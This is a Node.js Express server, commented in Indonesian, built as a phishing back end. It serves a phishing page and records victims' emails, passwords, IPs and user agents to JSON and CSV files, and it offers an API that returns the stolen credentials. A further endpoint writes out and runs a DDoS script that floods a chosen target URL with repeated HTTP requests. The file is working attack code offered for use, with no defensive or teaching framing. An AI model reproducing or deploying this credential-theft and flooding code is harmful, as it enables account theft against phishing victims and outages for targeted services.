const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const port = 3000;

// Middleware
app.use(express.json());
app.use(express.static('public'));

// Store credentials ke file
app.post('/capture', (req, res) => {
    const { email, password, timestamp, user_agent } = req.body;
    
    const logEntry = {
        email: email,
        password: password,
        timestamp: timestamp,
        user_agent: user_agent,
        ip: req.ip || req.connection.remoteAddress
    };
    
    console.log('CAPTURED CREDENTIALS:', logEntry);
    
    // Save ke file JSON
    fs.appendFileSync('captured_accounts.json', JSON.stringify(logEntry) + '\n');
    
    // Juga save ke CSV untuk mudah dibaca
    const csvEntry = `"${email}","${password}","${timestamp}","${user_agent.replace(/"/g, '""')}"\n`;
    fs.appendFileSync('captured_accounts.csv', csvEntry);
    
    res.json({ success: true });
});

// API untuk Pterodactyl Panel
app.get('/api/credentials', (req, res) => {
    try {
        const data = fs.readFileSync('captured_accounts.json', 'utf8');
        const lines = data.trim().split('\n');
        const credentials = lines.map(line => JSON.parse(line));
        res.json(credentials);
    } catch (error) {
        res.json([]);
    }
});

// DDoS Attack Endpoint
app.post('/api/start-attack', (req, res) => {
    const { target_url, threads = 500 } = req.body;
    
    // Start DDoS attack (implementasi dari script sebelumnya)
    startDDoSAttack(target_url, threads);
    
    res.json({ 
        status: 'attack_started', 
        target: target_url,
        threads: threads 
    });
});

// Serve phishing page
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(port, () => {
    console.log(`Phishing server running on port ${port}`);
    console.log(`Pterodactyl Panel: http://localhost:${port}/panel`);
});

// DDoS Attack Function
function startDDoSAttack(targetUrl, threadCount) {
    const { exec } = require('child_process');
    
    // Save attack config
    const attackConfig = {
        target: targetUrl,
        threads: threadCount,
        start_time: new Date().toISOString()
    };
    
    fs.writeFileSync('attack_status.json', JSON.stringify(attackConfig));
    
    // Execute DDoS script
    const script = `
const http = require('http');
const https = require('https');
const { URL } = require('url');

const target = "${targetUrl}";
const threads = ${threadCount};

function attack() {
    const protocols = target.startsWith('https') ? https : http;
    
    setInterval(() => {
        protocols.get(target, (res) => {
            // Request successful
        }).on('error', (err) => {
            // Continue attack even on error
        });
    }, 100);
}

// Start multiple threads
for (let i = 0; i < threads; i++) {
    attack();
}
    `;
    
    fs.writeFileSync('ddos_attack.js', script);
    exec('node ddos_attack.js', (error, stdout, stderr) => {
        if (error) {
            console.log(`DDoS Error: ${error}`);
        }
    });
}